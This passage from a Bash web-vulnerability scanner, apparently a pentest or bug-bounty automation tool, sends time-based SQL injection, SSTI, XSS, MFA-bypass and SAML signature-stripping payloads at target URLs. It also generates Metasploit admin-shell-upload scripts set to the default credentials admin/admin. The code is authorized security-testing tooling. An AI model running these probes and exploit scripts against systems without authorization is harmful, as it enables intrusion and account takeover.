    # with this file means scanned-zero (or time-boxed), not not-scanned.
    mkdir -p "$FINDINGS_DIR/upload"
    _upload_hits=$(count_vuln "$FINDINGS_DIR/upload/active_upload_probe.txt")
    _upload_boxed="false"
    [ "${_C0_TIMEOUT:-0}" = 1 ] && _upload_boxed="true"
    cat > "$FINDINGS_DIR/upload/status.json" <<EOF
{"check":"upload","ran":true,"time_boxed":${_upload_boxed},"budget_seconds":${CHECK0_BUDGET:-600},"candidates":${_upload_hits},"note":"empty candidate files mean scanned-zero, not not-scanned"}
EOF
fi

# ── Check 1: Custom nuclei templates (vikramaditya-tagged) ──────────────
# Runs the repo-local nuclei-templates/ directory so engagement-specific custom
# templates (e.g. CVE-2025-68645 Zimbra) execute alongside the official set.
# Must run BEFORE the per-tag SQLi pass so operator sees custom-template
# coverage even when --skip sqli is set.
if tool_ok nuclei && [ -d "$CUSTOM_NUCLEI_TEMPLATES" ] && [ -n "$(ls -A "$CUSTOM_NUCLEI_TEMPLATES" 2>/dev/null)" ]; then
    log_info "Check 1: Custom nuclei templates (${CUSTOM_NUCLEI_TEMPLATES})"
    nuclei -l "$ORDERED_SCAN" $NUCLEI_RATE_FLAGS -t "$CUSTOM_NUCLEI_TEMPLATES" \
        -severity low,medium,high,critical -silent \
        -o "$FINDINGS_DIR/cves_custom/nuclei_custom.txt" 2>/dev/null
    _nrc=$?
    _is_crash_rc "$_nrc" && _scan_crash "nuclei-custom" "$_nrc" "custom-template pass"
    CUSTOM_HITS=$(count_vuln "$FINDINGS_DIR/cves_custom/nuclei_custom.txt")
    [ "$CUSTOM_HITS" -gt 0 ] && log_ok "[CUSTOM-NUCLEI] $CUSTOM_HITS finding(s) — review $FINDINGS_DIR/cves_custom/"
fi

# ── Check 2: SQL Injection ──────────────────────────────────────────────
if ! skip_has sqli; then
    log_info "Check 2: SQL Injection"
    # 2a. Nuclei
    if tool_ok nuclei; then
        log_step "nuclei SQLi templates..."
        nuclei -l "$ORDERED_SCAN" $NUCLEI_RATE_FLAGS -tags sqli -severity medium,high,critical -silent -o "$FINDINGS_DIR/sqli/nuclei_sqli.txt" || true
    fi
    # 2b. Manual Linear-Scaling Probes
    PARAMS_FILE="$RECON_DIR/urls/with_params.txt"
    if [ -s "$PARAMS_FILE" ]; then
        # Cap scales with mode: 10 quick / 100 full / 25 default. Override with
        # SQLI_MAX (0 = all). Record the cap so the truncation is auditable
        # instead of a silent "tested 10, reported clean".
        SQLI_MAX="${SQLI_MAX:-$([ "$FULL_MODE" = "--full" ] && echo 100 || { [ "$QUICK_MODE" = "--quick" ] && echo 10 || echo 25; })}"
        PARAM_TOTAL=$(file_lines "$PARAMS_FILE")
        if [ "$SQLI_MAX" -gt 0 ] 2>/dev/null; then
            SQLI_FEED=$(head -"$SQLI_MAX" "$PARAMS_FILE")
            if [ "$PARAM_TOTAL" -gt "$SQLI_MAX" ]; then
                log_warn "[SQLI] Time-based probe capped at $SQLI_MAX of $PARAM_TOTAL parameterised URLs (SQLI_MAX=0 for all)"
                _mark_coverage "sqli" "time-based probe tested $SQLI_MAX/$PARAM_TOTAL parameterised URLs"
            fi
        else
            SQLI_FEED=$(cat "$PARAMS_FILE")
        fi
        log_step "Advanced SQLi verification on ${SQLI_MAX:-all} of $PARAM_TOTAL parameterised URLs..."
        printf '%s\n' "$SQLI_FEED" | while read -r url; do
            [ -z "$url" ] && continue
            T_START=$(date +%s%N); curl -sk -o /dev/null --max-time 10 "$url"; BASE_MS=$(( ($(date +%s%N) - T_START) / 1000000 ))
            P_COUNT=$(echo "$url" | grep -o "=" | wc -l | tr -d ' ')
            [ "$P_COUNT" -eq 0 ] && continue
            for i in $(seq 1 "$P_COUNT"); do
                # Cover the major engines, not just mysql/postgres: MSSQL
                # (WAITFOR DELAY), Oracle (dbms_pipe.receive_message), and a
                # stacked-query generic fallback. verify_sqli_poc re-confirms
                # the matched dialect with 1s/2s linear scaling.
                for dialect in "mysql" "postgres" "mssql" "oracle"; do
                    case "$dialect" in
                        mysql)    p="'%20AND%20SLEEP(2)--%20" ;;
                        postgres) p="'||pg_sleep(2)--%20" ;;
                        mssql)    p="';WAITFOR%20DELAY%20'0:0:2'--%20" ;;
                        oracle)   p="'||DBMS_PIPE.RECEIVE_MESSAGE(CHR(98),2)--%20" ;;
                    esac
                    # Fixed sed: use alternate delimiter and correct numeric occurrence
                    SU=$(echo "$url" | sed "s/=\([^&]*\)/=$p/$i")
                    TS=$(date +%s%N); curl -sk -o /dev/null --max-time 20 "$SU" >/dev/null 2>&1; RC=$?; TE=$(( ($(date +%s%N) - TS) / 1000000 ))
                    if [ "$RC" -eq 0 ] && [ "$((TE - BASE_MS))" -gt 1800 ]; then
                        if verify_sqli_poc "$url" "$i" "$dialect"; then
                            log_crit "EMPIRICAL SQLI POC: $url"
                            echo "[SQLI-POC-VERIFIED] dialect=$dialect param=$i url=$url" >> "$FINDINGS_DIR/sqli/timebased_candidates.txt"
                            break 2
                        else
                            log_vuln "SQLi Candidate (confirmed delay but not linear): $url"
                            echo "[SQLI-CANDIDATE] dialect=$dialect param=$i url=$url" >> "$FINDINGS_DIR/sqli/timebased_candidates.txt"
                        fi
                    elif [ "$RC" -eq 28 ]; then
                        # Curl TIMED OUT. A bare timeout is NOT SQLi evidence: a WAF /
                        # gateway commonly returns a FIXED ~18-20s timeout (HTTP 502) for
                        # ANY request carrying SQL metacharacters — indistinguishable from
                        # a real sleep by duration alone (max-time truncates both). Confirm
                        # via the 1s/2s LINEAR-SCALING check; a fixed block fails it (its
                        # D2≈0). Only a delay that SCALES with the injected sleep is real.
                        # (Was: blindly flagged any RC=28 >18s as [SQLI-TIMEOUT-CANDIDATE]
                        #  — the dominant false-positive source on WAF-fronted targets.)
                        if verify_sqli_poc "$url" "$i" "$dialect"; then
                            log_crit "EMPIRICAL SQLI POC (timeout path, scaling-confirmed): $url"
                            echo "[SQLI-POC-VERIFIED] dialect=$dialect param=$i url=$url" >> "$FINDINGS_DIR/sqli/timebased_candidates.txt"
                            break 2
                        fi
                        # else: fixed timeout / WAF block — NOT flagged (false positive).
                    fi
                done
            done
        done
    fi
fi

# ── Check 3: XSS ────────────────────────────────────────────────────────
if ! skip_has xss; then
    log_info "Check 3: XSS (dalfox + CSP analysis + XSStrike WAF bypass)"
    PARAMS_FILE="$RECON_DIR/urls/with_params.txt"

    # 3a — dalfox automated scan
    if tool_ok dalfox && [ -s "$PARAMS_FILE" ]; then
        DAL_OUT="$FINDINGS_DIR/xss/dalfox_results.txt"
        DAL_LIMIT=$([ "$QUICK_MODE" = "--quick" ] && echo 30 || echo 100)
        DAL_MAX_TIME=$([ "$QUICK_MODE" = "--quick" ] && echo 300 || echo 900)
        # Deduplicate by base-URL + sorted param keys to avoid scanning the same
        # endpoint N times with different random values (e.g. ?rand=1.234 variants)
        DAL_DEDUP_FILE=$(mktemp -t dalfox_dedup.XXXXXX 2>/dev/null \
            || mktemp /tmp/dalfox_dedup_XXXXXX 2>/dev/null \
            || echo "/tmp/dalfox_dedup_$$_$RANDOM.txt")
        : > "$DAL_DEDUP_FILE"
        python3 - "$PARAMS_FILE" "$DAL_DEDUP_FILE" <<'PYEOF' 2>/dev/null || cp "$PARAMS_FILE" "$DAL_DEDUP_FILE"
import sys
from urllib.parse import urlparse, parse_qs
seen = set()
with open(sys.argv[1]) as fin, open(sys.argv[2], 'w') as fout:
    for line in fin:
        url = line.strip()
        if not url:
            continue
        try:
            p = urlparse(url)
            key = (p.scheme, p.netloc, p.path, frozenset(parse_qs(p.query).keys()))
        except Exception:
            key = url
        if key not in seen:
            seen.add(key)
            fout.write(url + '\n')
PYEOF
        DEDUP_COUNT=$(wc -l < "$DAL_DEDUP_FILE" 2>/dev/null || echo 0)
        log_step "Running dalfox on up to $DAL_LIMIT URLs (deduped from $(wc -l < "$PARAMS_FILE") → ${DEDUP_COUNT}, timeout: ${DAL_MAX_TIME}s)..."
        # Single `timeout` (portable shim defined above delegates to gtimeout
        # when present). The old `head | gtimeout dalfox || timeout dalfox`
        # form fed head's stdin ONLY to the first command, so the fallback ran
        # with empty stdin and dalfox scanned zero URLs whenever gtimeout was
        # absent (the normal Linux case).
        head -"$DAL_LIMIT" "$DAL_DEDUP_FILE" \
            | timeout "$DAL_MAX_TIME" dalfox pipe --silence --no-spinner --skip-bav --timeout 15 -o "$DAL_OUT" 2>/dev/null \
            || true
        rm -f "$DAL_DEDUP_FILE"
        log_done "dalfox check done"
    fi

    # 3b — CSP header analysis on live hosts
    log_step "Analysing Content-Security-Policy headers..."
    # v10.2.1 — a missing/weak CSP header is a defense-in-depth HARDENING gap, NOT
    # an XSS vulnerability. Writing it under xss/ made the reporter render each line
    # as a CVSS-6.1 "Cross-Site Scripting" finding (a false positive). Classify it as
    # a LOW security-misconfiguration instead.
    mkdir -p "$FINDINGS_DIR/misconfig"
    CSP_WEAK="$FINDINGS_DIR/misconfig/csp_weak.txt"
    CSP_MISSING="$FINDINGS_DIR/misconfig/csp_missing.txt"
    # Resolve the live-hosts input. recon writes `live/urls.txt` (one URL per
    # line) — the old `live/live_hosts.txt` path never existed, so this check
    # iterated 0 hosts and silently reported 0 missing headers. Mirror the
    # canonical fallback chain from the "Resolve scan targets" block above, and
    # fall back to httpx_full.txt's first column when only that is present.
    CSP_INPUT=""
    for f in "$RECON_DIR/live/urls.txt" "$ORDERED_SCAN" "$PRIORITY_DIR/prioritized_hosts.txt"; do
        [ -s "$f" ] && CSP_INPUT="$f" && break
    done
    if [ -z "$CSP_INPUT" ] && [ -s "$RECON_DIR/live/httpx_full.txt" ]; then
        CSP_INPUT=$(mktemp -t scanner_csp.XXXXXX 2>/dev/null \
            || mktemp /tmp/scanner_csp_XXXXXX 2>/dev/null \
            || echo "/tmp/scanner_csp_$$_$RANDOM.txt")
        awk '{print $1}' "$RECON_DIR/live/httpx_full.txt" > "$CSP_INPUT"
        CSP_INPUT_TMP="$CSP_INPUT"
    fi
    if [ -z "$CSP_INPUT" ] || [ ! -s "$CSP_INPUT" ]; then
        log_warn "[CSP] No live-hosts input found (looked for live/urls.txt) — skipping security-header check"
    else
    while IFS= read -r host; do
        [ -z "$host" ] && continue
        # Follow redirects (-L) and use GET (-o /dev/null -D -), not HEAD: recon feeds http://
        # URLs, so `curl -I "$host"` read the 301 http->https redirect response — which carries
        # no CSP — and flagged "Missing CSP" on hosts whose FINAL https page sets a full CSP
        # (a false positive on well-hardened sites). Following to the final hop and reading its
        # headers as a browser would (GET; some servers omit CSP on HEAD) fixes that.
        if ! HDR=$(_csp_headers "$host" 2>/dev/null | tr -d '\r'); then
            _mark_coverage "csp" "HTTP/redirect check failed for $host; see off_scope_redirects.jsonl"
            continue
        fi
        CSP=$(echo "$HDR" | grep -i "^content-security-policy:" | cut -d: -f2-)
        if [ -z "$CSP" ]; then
            log_warn "[CSP-MISSING] No CSP header: $host"
            echo "[LOW] Missing Content-Security-Policy (CSP) response header — $host" >> "$CSP_MISSING"
        else
            # Flag dangerous directives
            WEAK=""
            echo "$CSP" | grep -qi "unsafe-inline"  && WEAK="$WEAK unsafe-inline"
            echo "$CSP" | grep -qi "unsafe-eval"    && WEAK="$WEAK unsafe-eval"
            # Wildcard source — match BOTH the quoted form ('*') AND a bare '*'
            # token (e.g. "default-src *"), bounded by whitespace/semicolon/EOL
            # so we don't match '*' inside a hostname like *.example.com? (that
            # is itself a wildcard host, also worth flagging — covered by the
            # bare-token match when space/`;`-delimited).
            echo "$CSP" | grep -qiE "(^|[[:space:];])('\\*'|\\*)([[:space:];]|$)" && WEAK="$WEAK wildcard-src"
            echo "$CSP" | grep -qi "data:"          && WEAK="$WEAK data-uri"
            if [ -n "$WEAK" ]; then
                log_vuln "[CSP-WEAK]$WEAK — $host"
                echo "[LOW] Weak Content-Security-Policy directives ($WEAK ) — $host" >> "$CSP_WEAK"
            fi
        fi
    done < <(head -50 "$CSP_INPUT")
    [ -n "${CSP_INPUT_TMP:-}" ] && rm -f "$CSP_INPUT_TMP"
    fi

    # 3c — XSStrike WAF-bypass scan (full mode only, requires tools/XSStrike)
    XSSSTRIKE_SCRIPT="$SCRIPT_DIR/tools/XSStrike/xsstrike.py"
    if [ "$FULL_MODE" = "--full" ] && [ -f "$XSSSTRIKE_SCRIPT" ] && [ -s "$PARAMS_FILE" ]; then
        log_step "Running XSStrike WAF-bypass scan (--full mode)..."
        XSS_WAF_OUT="$FINDINGS_DIR/xss/xsstrike_results.txt"
        XSS_LIMIT=10
        head -"$XSS_LIMIT" "$PARAMS_FILE" | while IFS= read -r url; do
            [ -z "$url" ] && continue
            python3 "$XSSSTRIKE_SCRIPT" --url "$url" --blind --skip-dom \
                2>/dev/null | grep -iE "xss|payload|vulnerable" >> "$XSS_WAF_OUT" || true
        done
        XSS_WAF_COUNT=$(count_vuln "$XSS_WAF_OUT")
        [ "$XSS_WAF_COUNT" -gt 0 ] && log_ok "[XSS-WAF] $XSS_WAF_COUNT XSStrike finding(s)"
        log_done "XSStrike WAF-bypass check done"
    fi
fi

# ── Check 4: SSTI ───────────────────────────────────────────────────────
if ! skip_has ssti; then
    log_info "Check 4: SSTI (reflected parameter probes)"
    PARAMS_FILE="$RECON_DIR/urls/with_params.txt"
    SSTI_OUT="$FINDINGS_DIR/ssti/ssti_candidates.txt"
    if [ -s "$PARAMS_FILE" ]; then
        # Removed associative array for Bash 3.2 compatibility
        # engines: jinja2, freemarker, thymeleaf, erb
        # v9.23 — robust SSTI confirmation. The old check grepped the injected
        # response for "\b49\b" (7*7), which matched coincidental "49" in minified
        # CSS/JS and any HTML — producing fake "SSTI CONFIRMED jinja2" on WordPress
        # STATIC assets (e.g. elementor-icons.min.css?ver={{7*7}}). Now we:
        #   (1) skip static-asset URLs (.css/.js/...) and pure cache-bust ?ver= params,
        #   (2) use a DISTINCTIVE canary (887*913=809831) unlikely to appear by chance,
        #   (3) confirm only when the RESULT appears in the injected response AND is
        #       ABSENT from a clean baseline fetch AND the literal expression is NOT
        #       reflected (reflected != evaluated).
        SSTI_ENGINES=("jinja2" "freemarker" "thymeleaf" "erb")
        SSTI_PAYLOADS=("{{887*913}}" "\${887*913}" "*{887*913}" "<%= 887*913 %>")
        SSTI_EXPR="887*913"        # literal expression — if reflected verbatim, NOT evaluated
        SSTI_RESULT="809831"       # 887*913 — distinctive evaluated result

        SSTI_LIMIT=$([ "$QUICK_MODE" = "--quick" ] && echo 20 || echo 50)
        log_step "Testing SSTI payloads on up to $SSTI_LIMIT URLs..."
        hit=0
        while IFS= read -r url; do
            [ -z "$url" ] && continue
            # Skip static assets — a ?ver= cache-buster on a .css/.js file is not a
            # template sink; injecting there and matching content is a false positive.
            base_path="${url%%\?*}"
            case "$base_path" in
                *.css|*.js|*.mjs|*.map|*.png|*.jpg|*.jpeg|*.gif|*.svg|*.ico|*.webp|*.woff|*.woff2|*.ttf|*.eot|*.pdf) continue ;;
            esac
            # Baseline (clean) response — if it already contains the canary result,
            # the match would be coincidental, so skip this URL.
            baseline=$(curl -sk --max-time 10 "$url" 2>/dev/null || true)
            echo "$baseline" | grep -qF "$SSTI_RESULT" && continue
            for idx in "${!SSTI_ENGINES[@]}"; do
                engine="${SSTI_ENGINES[$idx]}"
                payload="${SSTI_PAYLOADS[$idx]}"
                enc_payload=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$payload'''))" 2>/dev/null || echo "$payload")
                injected=$(echo "$url" | sed "s/=\([^&]*\)/=${enc_payload}/g")
                body=$(curl -sk --max-time 10 "$injected" 2>/dev/null || true)
                # CONFIRM only if the engine EVALUATED the canary: result present, and
                # the literal expression NOT reflected verbatim (reflection != execution).
                if echo "$body" | grep -qF "$SSTI_RESULT" && ! echo "$body" | grep -qF "$SSTI_EXPR"; then
                    log_crit "SSTI confirmed [$engine]: $injected"
                    echo "[SSTI-CONFIRMED] engine=$engine url=$injected result=$SSTI_RESULT" >> "$SSTI_OUT"
                    hit=$(( hit + 1 ))
                    break
                fi
            done
        done < <(head -"$SSTI_LIMIT" "$PARAMS_FILE")
        [ "$hit" -eq 0 ] && log_done "SSTI: clean"
    fi
fi

# ── Check 5: CMS Detection & MSF Generation ──────────────────────────────
if ! skip_has cms; then
    log_info "Check 5: CMS Detection & MSF Generation"
    head -50 "$ORDERED_SCAN" | while read -r url; do
        [ -z "$url" ] && continue
        RES=$(curl -sk --max-time 10 "$url" 2>/dev/null || true)
        CMS=""; if echo "$RES" | grep -qi "wp-content\|wordpress"; then CMS="wordpress"; elif echo "$RES" | grep -qi "drupal"; then CMS="drupal"; fi
        if [ -n "$CMS" ]; then
            log_vuln "$CMS detected: $url"
            MSF_RC="$FINDINGS_DIR/metasploit/${CMS}_$(echo "$url" | sed 's|[^a-z0-9]|_|g').rc"
            # Attempt to resolve IP for RHOSTS reliability
            HOST_PART=$(echo "$url" | cut -d'/' -f3 | cut -d':' -f1)
            RHOST_VAL=$(dig +short "$HOST_PART" | head -1)
            [ -z "$RHOST_VAL" ] && RHOST_VAL="$HOST_PART"
            
            echo "use exploit/unix/webapp/${CMS}_admin_shell_upload" > "$MSF_RC"
            echo "set RHOSTS $RHOST_VAL" >> "$MSF_RC"
            echo "set SSL $([[ "$url" == https* ]] && echo "true" || echo "false")" >> "$MSF_RC"
            echo "set TARGETURI /" >> "$MSF_RC"
            echo "set USERNAME admin" >> "$MSF_RC"
            echo "set PASSWORD admin" >> "$MSF_RC"
            log_ok "  Metasploit RC generated: $MSF_RC"
        fi
    done
fi

# ── Check 6: MFA / 2FA Bypass ─────────────────────────────────────────────────
if ! skip_has mfa; then
    log_info "Check 6: MFA / 2FA Bypass"
    mkdir -p "$FINDINGS_DIR/mfa"

    # Detect MFA/OTP endpoints from URL list
    MFA_ENDPOINTS=$(grep -iE "/(mfa|otp|2fa|verify|authenticate|token|totp|sms.code|auth.code)" \
        "$ORDERED_SCAN" 2>/dev/null | head -20 || true)

    if [ -n "$MFA_ENDPOINTS" ]; then
        while IFS= read -r url; do
            [ -z "$url" ] && continue
            BASE=$(echo "$url" | cut -d'?' -f1)

            # --- Test 1: Rate limit on OTP endpoint ---
            if [ "$ALLOW_STATE_CHANGES" = "1" ]; then
                log_step "Rate limit probe: $BASE"
                STATUS_CODES=$(for i in $(seq 1 15); do
                    curl -sk -o /dev/null -w "%{http_code}\n" --max-time 5 \
                        -X POST "$BASE" \
                        -H "Content-Type: application/json" \
                        -d '{"otp":"000000"}' 2>/dev/null || echo "ERR"
                done | sort | uniq -c | sort -rn | head -5)
            # Fire only when the endpoint actually responded with real HTTP
            # codes AND none of them is 429. The old `grep -qv "429\|ERR"`
            # matched if ANY single line was not 429, which is almost always
            # true (an initial 200 before throttling) → guaranteed false
            # positive even when rate limiting works. Requiring a 3-digit code
            # also suppresses a dead/unreachable endpoint whose histogram is
            # all-ERR/all-000 (curl failures), which carries no rate-limit signal.
                if echo "$STATUS_CODES" | grep -qE '[1-5][0-9]{2}' \
                    && ! echo "$STATUS_CODES" | grep -q "429"; then
                    # A missing 429 is (at most) a MEDIUM rate-limiting gap, NOT a CONFIRMED
                    # authentication bypass. mfa/ maps to the critical auth_bypass template, so
                    # writing it there shipped it as a fabricated CRITICAL 9.8. Route to
                    # manual_review as a lead (reporter also suppresses the prefix, belt+braces).
                    log_info "[MFA] No rate limit on OTP endpoint (manual-review lead): $BASE"
                    echo "[MFA-NO-RATE-LIMIT] $BASE | codes: $STATUS_CODES | missing 429 (medium rate-limit gap — manual review)" >> "$FINDINGS_DIR/manual_review/mfa_candidates.txt"
                fi
            else
                _mark_coverage "mfa-rate-limit" "OTP POST burst skipped; explicit state-change authorization was not supplied"
            fi

            # --- Test 2: MFA workflow skip (pre-MFA session to protected page) ---
            log_step "Workflow skip probe: $BASE"
            # Try accessing /dashboard, /home, /profile with a fresh (unauthenticated) session.
            # An HTTP 200 alone is NOT a finding: SPAs / soft-redirect login pages
            # return 200 with the login/landing shell for every path. Require
            # corroboration — the protected body must (a) DIFFER from the
            # unauthenticated baseline AND (b) NOT itself be a login page AND
            # (c) carry an authenticated marker (logout/session/welcome). Anything
            # weaker is recorded as a manual-review candidate, not a [VULN].
            HOST=$(echo "$url" | grep -oE "https?://[^/]+")
            # Unauthenticated baseline: a path that should require auth or 404.
            BASE_BODY=$(curl -sk --max-time 5 "$HOST/__mfa_baseline_$$_$RANDOM" 2>/dev/null | head -c 8192 || true)
            for PROTECTED in dashboard home profile account settings admin; do
                P_HDR=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                    "$HOST/$PROTECTED" 2>/dev/null || echo "0")
                [ "$P_HDR" = "200" ] || continue
                P_BODY=$(curl -sk --max-time 5 "$HOST/$PROTECTED" 2>/dev/null | head -c 8192 || true)
                # (b) skip if the protected body is itself a login/auth-required page
                if echo "$P_BODY" | grep -qiE "type=[\"']?password|sign[ -]?in|log[ -]?in|please (log|sign) in|authentication required"; then
                    continue
                fi
                # (a) must differ from the unauthenticated baseline shell
                if [ "$P_BODY" = "$BASE_BODY" ]; then
                    echo "[MFA-WORKFLOW-SKIP-CANDIDATE] $HOST/$PROTECTED (HTTP 200, body == unauth baseline — manual review)" >> "$FINDINGS_DIR/manual_review/mfa_candidates.txt"
                    continue
                fi
                # (c) authenticated marker present ⇒ confirmed; else manual candidate
                if echo "$P_BODY" | grep -qiE "log ?out|sign ?out|my account|welcome,?|session|dashboard|csrf[_-]?token"; then
                    log_vuln "[MFA] Protected endpoint accessible before MFA: $HOST/$PROTECTED"
                    echo "[MFA-WORKFLOW-SKIP] $HOST/$PROTECTED accessible (HTTP 200, authenticated content, differs from unauth baseline)" >> "$FINDINGS_DIR/mfa/findings.txt"
                else
                    echo "[MFA-WORKFLOW-SKIP-CANDIDATE] $HOST/$PROTECTED (HTTP 200, no auth marker — manual review)" >> "$FINDINGS_DIR/manual_review/mfa_candidates.txt"
                fi
            done

            # --- Test 3: Response manipulation canary ---
            # Check if server returns JSON with a success/failure flag (indicator only)
            if [ "$ALLOW_STATE_CHANGES" = "1" ]; then
                RESP=$(curl -sk --max-time 5 -X POST "$BASE" \
                    -H "Content-Type: application/json" \
                    -d '{"otp":"999999"}' 2>/dev/null || true)
                if echo "$RESP" | grep -qi '"success"\s*:\s*false\|"verified"\s*:\s*false\|"status"\s*:\s*"fail"'; then
                    # INDICATOR ONLY: the server merely REPORTS failure as a JSON flag for a WRONG
                    # OTP — that is SECURE behaviour, nothing was manipulated or bypassed. Writing
                    # it to mfa/findings.txt shipped a fabricated CRITICAL 9.8. It is a manual-review
                    # lead (try actually flipping the flag), not a finding.
                    log_info "[MFA] Response-flag present (manual-review lead — NOT a confirmed bypass): $BASE"
                    echo "[MFA-RESPONSE-MANIP] $BASE | server emits a JSON success flag — manually verify whether flipping false->true bypasses MFA" >> "$FINDINGS_DIR/manual_review/mfa_candidates.txt"
                fi
            fi

        done <<< "$MFA_ENDPOINTS"
    else
        log_warn "No MFA/OTP endpoints detected in URL list"
    fi
fi

# ── Check 7: SAML / SSO Attacks ───────────────────────────────────────────────
if ! skip_has saml; then
    log_info "Check 7: SAML / SSO Attack Surface"
    mkdir -p "$FINDINGS_DIR/saml"

    # Detect SAML/SSO endpoints
    SAML_ENDPOINTS=$(grep -iE "/(saml|sso|login|auth|oauth|acs|idp|sp.init|adfs|okta|ping.fed)" \
        "$ORDERED_SCAN" 2>/dev/null | head -20 || true)
    # Also check common SAML paths on live hosts.
    # recon never writes live/httpx_live.txt — use the canonical fallback chain
    # (live/urls.txt → ORDERED_SCAN → prioritized_hosts → httpx_full.txt col 1),
    # else this loop iterated zero hosts and the path probing silently no-op'd.
    LIVE_HOSTS=$(_resolve_live_hosts 20)
    [ -z "$LIVE_HOSTS" ] && log_warn "[SAML] No live-hosts input found (live/urls.txt) — path probing skipped"

    while IFS= read -r host; do
        [ -z "$host" ] && continue
        # A (fix): skip blanket-response (catchall/WAF) hosts — a host that returns the SAME
        # code to every path yields a false "endpoint found" for EVERY SAML path (real runs:
        # 100s of FPs on 403-to-everything WAF hosts).
        _bh="${host#*://}"; _bh="${_bh%%/*}"
        case ",$CATCHALL_HOSTS," in *"$_bh"*) continue ;; esac
        for SAML_PATH in "/saml/login" "/sso/saml" "/auth/saml" "/api/auth/saml" \
                         "/login/saml" "/saml/acs" "/saml/metadata" "/adfs/ls" \
                         "/.well-known/openid-configuration"; do
            CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 5 \
                "${host}${SAML_PATH}" 2>/dev/null || echo "0")
            # A (fix): only a genuinely reachable endpoint (200) or an SSO/IdP redirect (302)
            # is a real signal. 301 = generic redirect, 401/403 = blocked — NOT "found".
            case "$CODE" in
                200|302)
                    log_vuln "[SAML] Endpoint found (HTTP $CODE): ${host}${SAML_PATH}"
                    echo "[SAML-ENDPOINT] ${host}${SAML_PATH} | HTTP $CODE" >> "$FINDINGS_DIR/saml/endpoints.txt"
                    ;;
            esac
        done
    done <<< "$LIVE_HOSTS"

    # Metadata exposure check (reveals IdP certs, entity IDs — aids XSW)
    while IFS= read -r url; do
        [ -z "$url" ] && continue
        RESP=$(curl -sk --max-time 8 "$url" 2>/dev/null || true)
        if echo "$RESP" | grep -qi "EntityDescriptor\|IDPSSODescriptor\|X509Certificate"; then
            log_info "[SAML] Metadata exposed (manual-review lead): $url"
            echo "[SAML-METADATA-EXPOSED] $url | public metadata (aids XSW) — manual review, not a confirmed bypass" >> "$FINDINGS_DIR/manual_review/saml_candidates.txt"
            # Extract cert if present
            echo "$RESP" | grep -o '<X509Certificate>[^<]*' | head -3 >> "$FINDINGS_DIR/saml/certs.txt" 2>/dev/null || true
        fi
    done <<< "$(cat "$FINDINGS_DIR/saml/endpoints.txt" 2>/dev/null | awk '{print $2}' || true)"

    # Signature stripping test via /saml/acs — send stripped assertion.
    # A 200/302 alone does NOT prove ATO: a hardened ACS returns exactly those
    # codes when it REJECTS a malformed/unsigned assertion (re-render the login
    # form on 200, or redirect back to the IdP/login on 302). Asserting "CRITICAL
    # ATO" on status code alone is a false positive. Confirm acceptance only when
    # the response actually establishes an authenticated session (a session
    # Set-Cookie) AND any redirect target is NOT the login/error flow; otherwise
    # downgrade to a manual-verification candidate.
    ACS_URL=$(cat "$FINDINGS_DIR/saml/endpoints.txt" 2>/dev/null | grep "saml/acs\|saml/login" | head -1 | awk '{print $2}' || true)
    if [ -n "$ACS_URL" ] && [ "$ALLOW_STATE_CHANGES" = "1" ]; then
        # Minimal stripped SAMLResponse (no Signature element, synthetic NameID)
        STRIPPED_SAML=$(echo '<?xml version="1.0"?><samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"><saml:Assertion><saml:Subject><saml:NameID>admin@example.invalid</saml:NameID></saml:Subject></saml:Assertion></samlp:Response>' | base64 | tr -d '\n')
        SS_HDRS=$(curl -sk -D - -o /dev/null --max-time 8 \
            -X POST "$ACS_URL" \
            -d "SAMLResponse=${STRIPPED_SAML}" 2>/dev/null | tr -d '\r' || true)
        CODE=$(echo "$SS_HDRS" | grep -oiE "^HTTP/[0-9.]+ [0-9]+" | tail -1 | awk '{print $2}')
        SET_COOKIE=$(echo "$SS_HDRS" | grep -i "^set-cookie:")
        LOCATION=$(echo "$SS_HDRS" | grep -i "^location:" | head -1)
        case "$CODE" in 200|302)
            # Session-bearing cookie AND no redirect back to a login/auth/error flow
            if echo "$SET_COOKIE" | grep -qiE "session|sid|auth|jwt|token" \
               && ! echo "$LOCATION" | grep -qiE "login|signin|sign-in|error|denied|saml/(acs|login)|sso"; then
                log_vuln "[SAML] Signature stripping ACCEPTED (HTTP $CODE, session cookie set, non-login redirect): $ACS_URL — CRITICAL ATO"
                echo "[SAML-SIG-STRIP] $ACS_URL | HTTP $CODE | unsigned assertion established a session" >> "$FINDINGS_DIR/saml/findings.txt"
            else
                echo "[SAML-SIG-STRIP-CANDIDATE] $ACS_URL | HTTP $CODE | no session established — manual verification required" >> "$FINDINGS_DIR/manual_review/saml_candidates.txt"
            fi
            ;;
        esac
    elif [ -n "$ACS_URL" ]; then
        _mark_coverage "saml-signature-strip" "synthetic assertion POST skipped; explicit state-change authorization was not supplied"
    fi

    SAML_FINDINGS=$(count_vuln "$FINDINGS_DIR/saml/findings.txt")
    [ "$SAML_FINDINGS" -gt 0 ] && log_ok "[SAML] $SAML_FINDINGS finding(s) — review $FINDINGS_DIR/saml/"
fi

# ── Check 8: Import/Export Abuse (TOP100 #1 RCE surface) ─────────────────────
if ! skip_has import; then
    log_info "Check 8: Import/Export Feature Abuse"
    mkdir -p "$FINDINGS_DIR/import_export"

    # recon writes live/urls.txt, never live/httpx_live.txt — use the canonical
    # fallback chain so this check actually iterates hosts.
    LIVE_HOSTS=$(_resolve_live_hosts 30)
    [ -z "$LIVE_HOSTS" ] && log_warn "[IMPORT] No live-hosts input found (live/urls.txt) — endpoint probing skipped"

    while IFS= read -r host; do
        [ -z "$host" ] && continue
        # A (fix): skip blanket-response (catchall/WAF) hosts — a 403/301-to-everything host
        # otherwise flags EVERY import path as "endpoint exists" (real run: 423 FPs on one
        # WAF host).
        _bh="${host#*://}"; _bh="${_bh%%/*}"
        case ",$CATCHALL_HOSTS," in *"$_bh"*) continue ;; esac

        # ── Discover import/export endpoints ──
        # NOTE: loop var is ep_path, NOT PATH — overwriting $PATH here would
        # break the in-loop curl (and every external command afterwards, since
        # this while-read runs in the parent shell via a here-string).
        for ep_path in \
            "/import" "/export" "/api/import" "/api/export" \
            "/admin/import" "/admin/export" "/bulk/import" \
            "/api/v1/import" "/api/v2/import" \
            "/projects/import" "/repositories/import" \
            "/upload/import" "/data/import" "/migrate" \
            "/api/migrate" "/template/import" "/backup/restore"; do
